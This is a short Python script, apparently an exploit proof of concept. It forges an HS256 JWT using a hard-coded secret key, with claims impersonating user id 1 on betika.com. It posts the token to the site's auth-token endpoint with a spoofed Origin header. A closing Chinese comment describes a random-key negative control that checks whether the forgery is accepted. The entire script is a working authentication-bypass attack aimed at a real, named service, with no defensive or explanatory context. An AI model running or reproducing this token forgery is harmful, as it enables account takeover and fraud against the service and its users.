#!/usr/bin/env python3
import base64,hmac,hashlib,json,time,os,urllib.request
KEY=b"5eBOGiKXt7dsKwaaJcRX8owIH7BbJ8F9"
def b64(b): return base64.urlsafe_b64encode(b).rstrip(b'=')
def mktok(c,k):
    h=b64(json.dumps({"alg":"HS256","typ":"JWT"},separators=(',',':')).encode())
    p=b64(json.dumps(c,separators=(',',':')).encode())
    return (h+b'.'+p+b'.'+b64(hmac.new(k,h+b'.'+p,hashlib.sha256).digest())).decode()
now=int(time.time())
claims={"iss":"http://betika.com","sub":"1","id":"1","user_id":"1","profile_id":"1",
 "mobile":"254700000000","msisdn":"254700000000","name":"test",
 "iat":now,"nbf":now,"exp":now+300,
 "user":{"id":"1","user_id":"1","profile_id":"1","mobile":"254700000000","msisdn":"254700000000"}}
body=json.dumps({"token":mktok(claims,KEY)}).encode()
req=urllib.request.Request("https://stp.betika.com/auth-token",data=body,method="POST")
req.add_header("Content-Type","application/json"); req.add_header("Origin","https://www.betika.com")
r=urllib.request.urlopen(req,timeout=30); print(r.status, r.read())
# 阴性对照：同 claims 换随机密钥应回 400 {"message":"Invalid token"}